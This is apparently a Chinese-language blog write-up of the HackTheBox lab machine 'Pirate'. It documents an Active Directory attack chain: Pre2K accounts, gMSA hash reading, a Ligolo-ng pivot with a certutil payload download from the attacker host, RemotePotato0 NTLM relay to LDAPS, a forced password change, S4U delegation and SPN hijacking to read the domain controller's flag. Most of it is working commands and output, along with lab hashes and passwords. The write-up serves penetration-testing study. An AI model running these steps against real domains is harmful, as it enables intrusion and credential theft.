---
title: "HTB-Pirate"
date: 2026-12-10T20:00:00+08:00
draft: false
slug: "HTB-Pirate"
description: "HTB-Pirate"
categories: ["HTB"]
tags: ["学习笔记"]
---

![pirate-01](index.assets/pirate-01.png)

# HTB Pirate

> 目标：10.129.244.95（DC01.pirate.htb）
>  域名：pirate.htb（NetBIOS：PIRATE）
>  初始凭据：pentest / p3nt3st2025!&

这台机器的主线是一条完整的 AD 攻击链：先用普通域用户发现 Pre2K 计算机账户，再用计算机账户读取 gMSA 密码；随后通过 gMSA 登录 DC01 并借助它进入内网 WEB01。WEB01 上的 a.white 存在交互式登录会话，利用 RemotePotato0 触发它的 NTLM 认证，将认证中继到 DC01 的 LDAPS 后，可以借 a.white 修改 a.white_adm 的密码。最后利用 a.white_adm 的约束委派和 IT 组的 WriteSPN 权限，分别取得 user.txt 和 root.txt

攻击链可以概括为：

```text
pentest
  └─> Pre2K: MS01$ / EXCH01$
        └─> Domain Secure Servers
              └─> 读取 gMSA_ADFS_prod$ 的 NTLM
                    └─> WinRM 登录 DC01
                          └─> Ligolo 进入 192.168.100.0/24
                                └─> WEB01 上的 a.white 交互会话
                                      └─> RemotePotato0 + NTLM relay
                                            └─> 修改 a.white_adm 密码
                                                  ├─> 约束委派获取 Administrator@WEB01
                                                  │     └─> user.txt
                                                  └─> IT/WriteSPN
                                                        └─> 将 HTTP/WEB01
                                                            从 WEB01$ 搬到 DC01$
                                                              └─> root.txt
```

# 1. User

## 1.1 端口扫描

先进行全端口扫描：

```bash
nmap 10.129.244.95 -p- --min-rate 10000
```

开放端口主要有：

```text
53/tcp      domain
80/tcp      http
88/tcp      kerberos-sec
135/tcp     msrpc
139/tcp     netbios-ssn
389/tcp     ldap
445/tcp     microsoft-ds
464/tcp     kpasswd5
593/tcp     ncacn_http
636/tcp     ldapssl
2179/tcp    vmrdp
3268/tcp    globalcatLDAP
3269/tcp    globalcatLDAPssl
5985/tcp    wsman
9389/tcp    adws
```

再对关键端口进行服务识别：

```bash
nmap 10.129.244.95 -p 53,80,88,135,139,389,443,445,464,593,636,2179,3268,3269,5985,9389 -sCV -oN pirate_svc.txt
```

扫描结果表明目标是 Windows Server 2019 域控：

```text
53/tcp   open  domain   Simple DNS Plus
80/tcp   open  http     Microsoft IIS httpd 10.0
88/tcp   open  kerberos-sec
389/tcp  open  ldap     Domain: pirate.htb
445/tcp  open  microsoft-ds
636/tcp  open  ssl/ldap
3268/tcp open  ldap     Global Catalog
3269/tcp open  ssl/ldap Global Catalog
5985/tcp open  http     WinRM
9389/tcp open  mc-nmf   AD Web Services
```

这里有两个非常重要的结果：

```text
|_clock-skew: mean: 6h59m59s
smb2-security-mode:
|  3:1:1:
|_ Message signing enabled and required
```

目标 DC 的时间比本机快大约 7 小时，而 Kerberos 默认只容忍几分钟的时间偏差。因此后面所有 Kerberos 操作之前，都必须先同步时间。SMB 签名在 DC01 上是强制的，所以不能把 DC01 当成普通的 SMB relay 目标；后面中继选择的是 LDAPS

先同步时间并关闭可能会把时间改回去的服务：

```bash
timedatectl set-ntp false
systemctl disable --now systemd-timesyncd 2>/dev/null
systemctl disable --now chronyd 2>/dev/null
systemctl disable --now ntp 2>/dev/null
ntpdate -b -u 10.129.244.95
ntpdate -q -u 10.129.244.95
```

将域名写入 /etc/hosts：

```bash
cat >> /etc/hosts <<'EOF'
10.129.244.95 pirate.htb DC01.pirate.htb DC01
192.168.100.2 WEB01.pirate.htb WEB01
EOF
```

后续在 SPN 劫持完成后，需要临时把 WEB01.pirate.htb 改为指向 DC01，具体会在最后说明

## 1.2 SMB、LDAP 和 BloodHound

使用初始凭据枚举 SMB 共享：

```bash
nxc smb 10.129.244.95 -u pentest -p 'p3nt3st2025!&' --shares
SMB  10.129.244.95  445  DC01  [+] pirate.htb\pentest:p3nt3st2025!&
SMB  10.129.244.95  445  DC01  Share      Permissions  Remark
SMB  10.129.244.95  445  DC01  ADMIN$                 Remote Admin
SMB  10.129.244.95  445  DC01  C$                     Default share
SMB  10.129.244.95  445  DC01  IPC$       READ         Remote IPC
SMB  10.129.244.95  445  DC01  NETLOGON   READ         Logon server share
SMB  10.129.244.95  445  DC01  SYSVOL     READ         Logon server share
```

没有发现可写共享，NETLOGON 和 SYSVOL 也只有读取权限。继续枚举域用户：

```bash
nxc ldap 10.129.244.95 -u pentest -p 'p3nt3st2025!&' --users
```

为了查看域内用户、计算机、组以及 ACL 关系，使用 BloodHound：

```bash
bloodhound-python -u pentest -p 'p3nt3st2025!&' -d pirate.htb -ns 10.129.244.95 -dc DC01.pirate.htb -c all --zip
```

第一次运行时如果看到：

```text
WARNING: Failed to get Kerberos TGT.
Falling back to NTLM authentication.
Error: unpack requires a buffer of 4 bytes
```

这不一定是密码错误，结合前面的 clock-skew，优先检查本机和 DC 的时间。同步时间后重新运行即可
 BloodHound 中可以看到：

- 域内存在两个预创建计算机账户：MS01$ 和 EXCH01$；
- MS01$ 属于 Domain Secure Servers；
- Domain Secure Servers 对两个 gMSA 具有 ReadGMSAPassword；
- a.white 和 a.white_adm 是后续攻击链中的关键用户；
- a.white_adm 的约束委派目标是 HTTP/WEB01；
- a.white_adm 所属的 IT 组对计算机对象拥有 WriteSPN 权限。

![pirate-02](index.assets/pirate-02.png)

![pirate-03](index.assets/pirate-03.png)

这里也顺手检查 ADCS，但它不是本题的主线：

```bash
certipy-ad find -u pentest@pirate.htb -p 'p3nt3st2025!&' -dc-ip 10.129.244.95 -vulnerable -stdout
```

结果中 CA 的 Web Enrollment 没有启用，ADFSSSLSigning 虽然显示 ESC17，但还需要其他前置权限，所以这个就不中嘞

## 1.3 Pre2K：获取计算机账户

Pre-Windows 2000（Pre2K）计算机账户指的是已经在域中创建、但还没有完成正常计算机初始化的账户。很多环境会把这类账户的初始密码设置为：

```text
计算机名小写，并去掉末尾的 $
```

因此：

```text
MS01$   ->   ms01
EXCH01$ ->   exch01
```

使用 NetExec 的 pre2k 模块枚举：

```bash
nxc ldap 10.129.244.95 -u pentest -p 'p3nt3st2025!&' -M pre2k
```

成功结果：

```text
LDAP    10.129.244.95  389  DC01  [+] pirate.htb\pentest:p3nt3st2025!&
PRE2K   10.129.244.95  389  DC01  Pre-created computer account: MS01$
PRE2K   10.129.244.95  389  DC01  Pre-created computer account: EXCH01$
PRE2K   10.129.244.95  389  DC01  [+] Found 2 pre-created computer accounts.
PRE2K   10.129.244.95  389  DC01  [+] Successfully obtained TGT for ms01@pirate.htb
PRE2K   10.129.244.95  389  DC01  [+] Successfully obtained TGT for exch01@pirate.htb
```

NetExec 会把票据保存在：

```text
/root/.nxc/modules/pre2k/ccache
```

也可以手工使用默认密码申请票据：

```bash
echo 'ms01' | KRB5CCNAME=/root/ms01.ccache kinit 'MS01$@PIRATE.HTB'
echo 'exch01' | KRB5CCNAME=/root/exch01.ccache kinit 'EXCH01$@PIRATE.HTB'
klist -c /root/ms01.ccache
```

这里最容易踩到的坑就是 Kerberos 时间偏差，出现下面的错误

```text
KRB_AP_ERR_SKEW
unpack requires a buffer of 4 bytes
KDC_ERR_PREAUTH_FAILED
```

先执行：

```bash
ntpdate -b -u 10.129.244.95
```

再重新申请票据。不要一看到 PREAUTH_FAILED 就直接认为密码不对

Pasted image 20261209213214.png

## 1.4 读取 gMSA 密码

使用初始用户 pentest 直接执行 --gmsa 没有权限读取 gMSA 密码，MS01$ 属于 Domain Secure Servers，这个组拥有读取 gMSA 密码的权限，改用 MS01$：

```bash
nxc ldap 10.129.244.95 -u 'ms01$' -p ms01 -k --gmsa
LDAP  10.129.244.95  389  DC01  [+] pirate.htb\ms01$:ms01
LDAP  10.129.244.95  389  DC01  [*] Getting GMSA Passwords

Account: gMSA_ADCS_prod$
NTLM: 7ff44cbedce6485d6214f61b1aefa611
PrincipalsAllowedToReadPassword: Domain Secure Servers

Account: gMSA_ADFS_prod$
NTLM: 8655a2ee6500e11dc0d33a9f14e1804a
PrincipalsAllowedToReadPassword: Domain Secure Servers
```

本次记录中真正用于登录的是：

```text
gMSA_ADFS_prod$ : 8655a2ee6500e11dc0d33a9f14e1804a
```

参数 -k 很重要，它表示使用 Kerberos 认证。若不带 -k，可能会因为绑定方式不同而读不到 gMSA

## 1.5 使用 gMSA 登录 DC01

先验证 WinRM：

```bash
nxc winrm 10.129.244.95 -u 'gMSA_ADFS_prod$' -H '8655a2ee6500e11dc0d33a9f14e1804a'
WINRM  10.129.244.95  5985  DC01
[+] pirate.htb\gMSA_ADFS_prod$:8655a2ee6500e11dc0d33a9f14e1804a (Pwn3d!)
```

使用 Evil-WinRM 连接：

```bash
evil-winrm -i 10.129.244.95 -u 'gMSA_ADFS_prod$' -H '8655a2ee6500e11dc0d33a9f14e1804a'
```

进入后查看网卡：

```powershell
ipconfig
Ethernet adapter vEthernet (Switch01):
   IPv4 Address . . . . . . : 192.168.100.1

Ethernet adapter Ethernet0 2:
   IPv4 Address . . . . . . : 10.129.244.95
```

需要通过 DC01 建立隧道

## 1.6 使用 Ligolo-ng 进入内网

### 1.6.1 准备代理和 Agent

我用mac打的，所以 Kali 是 ARM64，代理端要下载 linux_arm64 版本；目标 Windows 是 x64，Agent 要下载 windows_amd64 版本：

```bash
mkdir -p /opt/ligolo
cd /opt/ligolo
curl -sL -o proxy.tar.gz https://github.com/nicocha30/ligolo-ng/releases/download/v0.9.3/ligolo-ng_proxy_0.9.3_linux_arm64.tar.gz
curl -sL -o agent.zip https://github.com/nicocha30/ligolo-ng/releases/download/v0.9.3/ligolo-ng_agent_0.9.3_windows_amd64.zip
tar xzf proxy.tar.gz
unzip -o agent.zip
chmod +x proxy
file proxy agent.exe
```

file 应该看到代理是 ARM64 ELF、Agent 是 Windows x86-64 PE 文件。GitHub release 资产通常是压缩包，直接把下载失败的几字节文本当成 exe 上传，会出现：

```text
The specified executable is not a valid application for this OS platform
```

刚开始老是弄不上，没查出来是什么问题我靠

### 1.6.2 启动 proxy

在 Kali 上启动代理：

```bash
cd /opt/ligolo
./proxy -selfcert -laddr 0.0.0.0:11601
```

如果使用 0.9.3，程序可能会询问是否开启 WebUI。BloodHound CE 常常已经占用 8080 端口，如果看到端口冲突，可以选择不开启 WebUI，或者先停止占用 8080 的服务。

### 1.6.3 将 Agent 放到 DC01

在 Evil-WinRM 中上传：

```text
upload agent.exe C:\Windows\Temp/agent.exe
```

也可以使用 HTTP 服务和 certutil：

```bash
cd /opt/ligolo
python3 -m http.server 8001
certutil -urlcache -f http://10.10.16.254:8001/agent.exe C:\Windows\Temp/agent.exe
```

然后在 DC01 的 Evil-WinRM 会话中以前台方式运行：

```powershell
C:\Windows\Temp/agent.exe --connect 10.10.16.254:11601 --ignore-cert
```

Kali 上的 proxy 应该出现：

```text
Agent joined
```

不要使用 Start-Process 或 nxc winrm -X 在后台启动 Agent。WinRM 会话关闭后，Windows 的 job object 可能会把子进程一起杀掉，表现为代理端出现 session shutdown 或连接停在 SYN-RECV。运行 Agent 的 Evil-WinRM 窗口必须一直保持打开

### 1.6.4 创建路由

在 Ligolo-ng 控制台中选择 Agent：

```text
session
```

选择：

```text
PIRATE\gMSA_ADFS_prod$@DC01
```

创建 tun 接口并添加内网路由：

```text
interface_create --name ligolo
tunnel_start --tun ligolo
route_add --name ligolo --route 192.168.100.0/24
```

不同版本的 Ligolo-ng 也可能把最后一条命令显示为：

```text
interface_add_route --name ligolo --route 192.168.100.0/24
```

只需要使用当前版本帮助中对应的命令即可。不要直接使用会自动添加大量路由的 autoroute，否则可能把访问 DC01 的流量也绕进隧道。

在 Kali 验证：

```bash
ip -br a | grep ligolo
ip route | grep 192.168.100
ping -c 2 192.168.100.2
```

能收到回复后，再扫描 WEB01：

```bash
nmap 192.168.100.2 -sCV
```

WEB01 的关键端口：

```text
80/tcp    IIS
135/tcp   MSRPC
139/tcp   NetBIOS
445/tcp   SMB
5985/tcp  WinRM
```

WEB01 的 SMB 签名不是强制的，这一点和 DC01 不同；真正的中继目标仍然是 DC01 的 LDAPS。

## 1.7 登录 WEB01 并确认 a.white 会话

使用同一个 gMSA 登录内网主机：

```bash
nxc winrm 192.168.100.2 -u 'gMSA_ADFS_prod$' -H '8655a2ee6500e11dc0d33a9f14e1804a'
evil-winrm -i 192.168.100.2 -u 'gMSA_ADFS_prod$' -H '8655a2ee6500e11dc0d33a9f14e1804a'
```

进入 WEB01 后，可以看到 a.white 的用户目录，并且 Winlogon 配置显示当前机器使用 a.white 自动登录：

```powershell
reg query "HKLM/SOFTWARE/Microsoft/Windows NT/CurrentVersion/Winlogon" /v DefaultUserName
reg query "HKLM/SOFTWARE/Microsoft/Windows NT/CurrentVersion/Winlogon" /v AutoAdminLogon
```

结果中可以看到：

```text
DefaultUserName  REG_SZ  a.white
AutoAdminLogon   REG_SZ  1
```

直接执行 query user 或 qwinsta 可能会显示没有会话，这是因为当前 WinRM 是非交互式会话。把正确版本的 RunasCs 上传到 WEB01，然后使用登录类型 9 创建交互式进程：

```text
upload RunasCs.exe C:\Windows\Temp/RunasCs.exe
C:\Windows\Temp/RunasCs.exe whatever whatever "query user" -l 9
```

成功时可以看到类似结果：

```text
USERNAME   SESSIONNAME  ID  STATE   IDLE TIME  LOGON TIME
a.white    console      1   Active  none       ...
```

这一步很关键。RemotePotato0 需要触发目标机器上已有的交互式用户进行 NTLM 认证；如果没有 a.white 的 Active 会话，后面的中继不会有可用的认证来源。

## 1.8 Cross-Session NTLM Relay

这一阶段的目标是：

```text
WEB01 上 a.white 的 NTLM
        └─> Kali 的 HTTP 服务
              └─> 中继到 DC01 的 LDAPS
                    └─> 得到 a.white 的 LDAP shell
```

### 1.8.1 用 socat 转发 135

在 Kali 上先启动 socat：

```bash
socat TCP-LISTEN:135,bind=10.10.16.254,fork,reuseaddr TCP:192.168.100.2:9999
```

10.10.16.254 是本次连接中的 Kali tun0 地址，实际使用时请通过 ip a show tun0 确认。监听端口必须是 135，因为 DCOM 客户端的 OXID 解析会固定访问 135。目标端的 135 流量再由 socat 转发到 WEB01 上 RemotePotato0 的 9999 端口

socat 必须先启动，因为 ntlmrelayx 默认也会尝试监听 135。如果先启动 ntlmrelayx，再启动 socat，会遇到：

```text
Address already in use
```

此时先停止占用 135 的进程，再按 socat → ntlmrelayx → RemotePotato0 的顺序重新启动

### 1.8.2 启动 ntlmrelayx

```bash
ntlmrelayx.py -t ldaps://10.129.244.95 --remove-mic --http-port 80 -smb2support --no-da --no-acl --no-validate-privs -i
```

关键参数说明：

| 参数                     | 作用                                |
| ------------------------ | ----------------------------------- |
| -t ldaps://10.129.244.95 | 将认证中继到 DC01 的 LDAPS          |
| --remove-mic             | 移除 NTLM MIC，兼容中继场景         |
| --http-port 80           | 接收 RemotePotato0 发来的 HTTP NTLM |
| --no-da                  | 不自动尝试添加域管权限              |
| --no-acl                 | 不自动修改 ACL                      |
| --no-validate-privs      | 不做额外权限验证                    |
| -i                       | 成功后开启交互式 LDAP shell         |

DC01 的 SMB 签名是强制的，因此没有选择中继到 SMB；这里选择 LDAPS 是因为后面要修改 a.white_adm 的密码，而 Active Directory 要求密码修改在加密连接上完成。若中继到普通 LDAP，LDAP shell 中执行 change_password 会返回：

```text
WILL_NOT_PERFORM
```

看到下面的输出就可以继续：

```text
Servers started, waiting for connections
```

不要让带 -i 的 ntlmrelayx 因为 stdin EOF 自己退出。最稳妥的方式是前台运行；如果必须后台运行，可以保持 stdin：

```bash
setsid nohup bash -c 'tail -f /dev/null | ntlmrelayx.py -t ldaps://10.129.244.95 --remove-mic --http-port 80 -smb2support --no-da --no-acl --no-validate-privs -i' >/tmp/relay.log 2>&1 &
```

### 1.8.3 使用 RemotePotato0 触发认证

将正确的 RemotePotato0 上传到 WEB01：

```text
upload RemotePotato0.exe C:\Windows\Temp/RemotePotato0.exe
```

在 WEB01 上执行：

```powershell
C:\Windows\Temp/RemotePotato0.exe -m 0 -r 10.10.16.254 -x 10.10.16.254 -p 9999
```

参数含义：

| 参数    | 作用                                      |
| ------- | ----------------------------------------- |
| -m 0    | 使用 Rpc2Http 跨协议中继模式              |
| -r      | Kali 上的 HTTP relay 地址                 |
| -x      | Kali 上的 OXID 解析器地址                 |
| -p 9999 | RemotePotato0 的 Rogue OXID Resolver 端口 |

如果出现 0x800706bf 或 0x800706ba，先检查：

```bash
ping -c 2 192.168.100.2
nc -zv 192.168.100.2 9999
ss -ltnp | grep -E ':(80|135|11000)'
```

通常原因是 Ligolo 会话断开、socat 没有转发成功，或者 ntlmrelayx 已经因为 stdin EOF 退出。隧道正常、135 和 80 都在监听后再重新触发。

成功时 RemotePotato0 端会显示：

```text
[+] Got NTLM type 3 AUTH message from PIRATE\a.white with hostname WEB01
[+] Relaying seems successfull, check ntlmrelayx output!
```

ntlmrelayx 端会显示：

```text
[*] (HTTP): Authenticating connection from PIRATE/A.WHITE
    against ldaps://10.129.244.95 SUCCEED [1]
[*] Started interactive Ldap shell via TCP on 127.0.0.1:11000
```

### 1.8.4 通过 LDAP shell 修改密码

在 Kali 上连接一次性的 LDAP shell：

```bash
nc 127.0.0.1 11000
```

确认当前身份：

```text
whoami
```

输出应为：

```text
u:PIRATE\a.white
```

利用 a.white 对 a.white_adm 的 ForceChangePassword 权限修改密码：

```text
change_password a.white_adm Admin123
```

成功结果：

```text
Got User DN: CN=Angela W. ADM,CN=Users,DC=pirate,DC=htb
Attempting to set new password of: Admin123
Password changed successfully!
```

验证新密码：

```bash
nxc smb 10.129.244.95 -u a.white_adm -p 'Admin123'
```

如果此处返回 WILL_NOT_PERFORM，说明当前中继实际落到了普通 LDAP，而不是 LDAPS。回到 ntlmrelayx，确认目标参数是：

```text
-t ldaps://10.129.244.95
```

## 1.9 约束委派：获取 user.txt

现在已经拥有：

```text
a.white_adm : Admin123
```

先查询该用户的委派配置：

```bash
nxc ldap dc01.pirate.htb -u a.white_adm -p 'Admin123' --query "(sAMAccountName=a.white_adm)" "msDS-AllowedToDelegateTo"
```

结果包含：

```text
msDS-AllowedToDelegateTo: http/WEB01.pirate.htb
msDS-AllowedToDelegateTo: HTTP/WEB01
```

也可以使用 ldapsearch 查看 UAC 和委派属性：

```bash
ldapsearch -x -H ldap://10.129.244.95 -D 'a.white_adm@pirate.htb' -w 'Admin123' -b 'DC=pirate,DC=htb' '(sAMAccountName=a.white_adm)' userAccountControl msDS-AllowedToDelegateTo
```

本次记录中的 userAccountControl 为 16843264，其中包含协议转换标志 TRUSTED_TO_AUTH_FOR_DELEGATION。这意味着 a.white_adm 可以通过 S4U 代表其他用户向允许的服务申请票据。

先申请 HTTP 服务票据：

```bash
ntpdate -b -u 10.129.244.95
impacket-getST -spn HTTP/WEB01.pirate.htb -impersonate Administrator 'pirate.htb/a.white_adm:Admin123' -dc-ip 10.129.244.95
```

如果需要直接使用 SMB 读取文件，可以在申请时使用 -altservice cifs：

```bash
impacket-getST -spn HTTP/WEB01.pirate.htb -impersonate Administrator -altservice cifs 'pirate.htb/a.white_adm:Admin123' -dc-ip 10.129.244.95
```

设置 ccache：

```bash
export KRB5CCNAME=/root/Administrator@cifs_WEB01.pirate.htb@PIRATE.HTB.ccache
```

验证票据可以访问 WEB01：

```bash
nxc smb WEB01.pirate.htb -k --use-kcache --shares
```

用 Impacket SMB 客户端读取 a.white 桌面的 user flag：

```bash
impacket-smbclient -k -no-pass WEB01.pirate.htb
use C$
cd Users\a.white\Desktop
get user.txt
exit
cat /root/user.txt
5f2fcbc534c6d990dcb3d546c2777d6e
```

如果使用原始 HTTP 票据通过 Evil-WinRM 登录 WEB01，也可以在 C:\Users\a.white\Desktop/ 中读取同一个文件；但当前 NetExec 版本下 WinRM + Kerberos 有时会出现：

```text
'NoneType' object has no attribute 'execute_ps'
```

所以这里使用 -altservice cifs 后通过 SMB 读取更稳定

## 1.10 SPN 劫持：获取 root.txt

### 1.10.1 原理

当前 a.white_adm 的约束委派目标仍然是：

```text
HTTP/WEB01.pirate.htb
```

正常情况下，这个 SPN 属于 WEB01$，所以 S4U2Proxy 得到的是 WEB01 服务票据，只能在 WEB01 上使用

BloodHound 显示 a.white_adm 所属的 IT 组拥有计算机对象的 WriteSPN 权限。SPN 在域内必须唯一，因此可以：

1. 从 WEB01$ 删除 http/WEB01.pirate.htb；
2. 把同一个 SPN 添加到 DC01$；
3. 再次申请同样的 HTTP/WEB01.pirate.htb 票据

这样委派配置看起来没有变化，但这个 SPN 的实际拥有者已经变成 DC01$。新票据由 DC01 的机器账户密钥加密，因此可以把票据用于访问域控

### 1.10.2 移动 SPN

从 WEB01$ 删除 SPN：

```bash
bloodyAD -d pirate.htb --host 10.129.244.95 -u a.white_adm -p 'Admin123' msldap delspn 'CN=WEB01,CN=COMPUTERS,DC=PIRATE,DC=HTB' 'http/WEB01.pirate.htb'
```

将 SPN 添加到 DC01$：

```bash
bloodyAD -d pirate.htb --host 10.129.244.95 -u a.white_adm -p 'Admin123' msldap addspn 'CN=DC01,OU=DOMAIN CONTROLLERS,DC=PIRATE,DC=HTB' 'http/WEB01.pirate.htb'
```

验证：

```bash
ldapsearch -x -H ldap://10.129.244.95 -D 'a.white_adm@pirate.htb' -w 'Admin123' -b 'DC=pirate,DC=htb' '(|(sAMAccountName=DC01$)(sAMAccountName=WEB01$))' dn servicePrincipalName 2>/dev/null | grep -iE '^dn:|servicePrincipalName:.*WEB01'
```

关键结果应该类似：

```text
dn: CN=DC01,OU=Domain Controllers,DC=pirate,DC=htb
servicePrincipalName: http/WEB01.pirate.htb

dn: CN=WEB01,CN=Computers,DC=pirate,DC=htb
servicePrincipalName: HTTP/WEB01
```

注意 WEB01$ 上的 FQDN SPN 已经被删除，而 DC01$ 上出现了 http/WEB01.pirate.htb。

### 1.10.3 修改 WEB01 的解析

此时票据中的服务名仍然是 WEB01.pirate.htb，但这个服务名现在由 DC01$ 持有。为了让连接落到 DC01，需要临时修改 /etc/hosts：

```bash
sed -i '/WEB01/d' /etc/hosts
echo '10.129.244.95 WEB01.pirate.htb WEB01' >> /etc/hosts
grep WEB01 /etc/hosts
```

这一步不能省略。否则 WEB01.pirate.htb 仍然会解析到 192.168.100.2，票据和实际服务端就对不上。

### 1.10.4 重新申请 Administrator 票据

清理旧票据后重新申请：

```bash
rm -f /root/*.ccache
impacket-getST -spn HTTP/WEB01.pirate.htb -impersonate Administrator -altservice cifs 'pirate.htb/a.white_adm:Admin123' -dc-ip 10.129.244.95
```

设置新票据：

```bash
export KRB5CCNAME=/root/Administrator@cifs_WEB01.pirate.htb@PIRATE.HTB.ccache
```

连接名义上的 WEB01，实际会访问 DC01：

```bash
impacket-smbclient -k -no-pass WEB01.pirate.htb
```

读取域控本地管理员桌面的 root flag：

```text
use C$
cd Users\Administrator\Desktop
get root.txt
exit
cat /root/root.txt
a93b6d9e3ff34d6378cf89e66705631e
```

也可以申请不带 -altservice cifs 的 HTTP 票据，然后尝试使用 WinRM：

```bash
impacket-getST -spn HTTP/WEB01.pirate.htb -impersonate Administrator 'pirate.htb/a.white_adm:Admin123' -dc-ip 10.129.244.95
export KRB5CCNAME=/root/Administrator@HTTP_WEB01.pirate.htb@PIRATE.HTB.ccache
nxc winrm WEB01.pirate.htb -k --use-kcache --kdcHost 10.129.244.95 -X "whoami"
```

但在本次 NetExec/Evil-WinRM 组合中，WinRM 执行命令可能遇到 execute_ps 错误，直接使用 cifs 票据配合 SMB 读取 C$ 更可靠

### 1.10.5 DCSync 尝试为什么失败

在拿到 Administrator 服务票据后，也尝试过：

```bash
impacket-secretsdump -k -no-pass dc01.pirate.htb
```

返回：

```text
Policy SPN target name validation might be restricting full DRSUAPI dump.
Try -just-dc-user
```

继续指定用户：

```bash
impacket-secretsdump -k -no-pass -just-dc-user Administrator dc01.pirate.htb
```

又得到：

```text
KDC_ERR_PREAUTH_FAILED
```

原因是当前 ccache 中主要是 S4U 得到的服务票据，不是一个可以再次用于任意 Kerberos 交换的普通 TGT；同时 SPN target name validation 也会限制通过错误的服务名执行 DRSUAPI。既然已经能够通过 Kerberos SMB 读取 DC01 的 C$，就没有必要继续纠结 DCSync，直接读取 root.txt 即可完成靶机

# 2. 常见报错与排查

这次打靶机遇到的问题整理：

| 现象                                                | 原因                                     | 处理                                  |
| --------------------------------------------------- | ---------------------------------------- | ------------------------------------- |
| unpack requires a buffer of 4 bytes                 | Kerberos 时间偏差                        | ntpdate -b -u 10.129.244.95           |
| KRB_AP_ERR_SKEW                                     | 本机与 DC 时间差过大                     | 关闭自动对时后重新同步                |
| KDC_ERR_PREAUTH_FAILED                              | 可能是时钟、票据或服务名不匹配           | 先检查时间和 KRB5CCNAME               |
| Agent 连接后立即断开                                | WinRM job object 杀掉了后台 Agent        | 在保持打开的 Evil-WinRM 中前台运行    |
| The specified executable is not a valid application | 下载到的是错误页面或不匹配架构的文件     | 下载 release 压缩包并用 file 检查     |
| socat 报 Address already in use                     | 135 已被 ntlmrelayx 或旧 socat 占用      | fuser -k 135/tcp 后先启动 socat       |
| RemotePotato0 报 0x800706bf / 0x800706ba            | 隧道、socat 或 WEB01 的 9999 不通        | 先 ping WEB01，再检查 135 转发        |
| RemotePotato0 报连接 80 失败                        | ntlmrelayx 没有监听 HTTP                 | 检查 ss -ltnp \| grep :80             |
| LDAP shell 改密返回 WILL_NOT_PERFORM                | 中继到的是普通 LDAP                      | 目标必须写成 ldaps://10.129.244.95    |
| please, select an agent using the session command   | Ligolo 没选中会话                        | 先执行 session                        |
| WinRM 出现 execute_ps 错误                          | 当前工具版本对 Kerberos WinRM 的兼容问题 | 使用 -altservice cifs 后通过 SMB 读取 |
| secretsdump 提示 SPN validation                     | 服务票据不能直接完成完整 DRSUAPI         | 直接通过 C$ 读取 flag                 |

![pirate-04](index.assets/pirate-04.png)
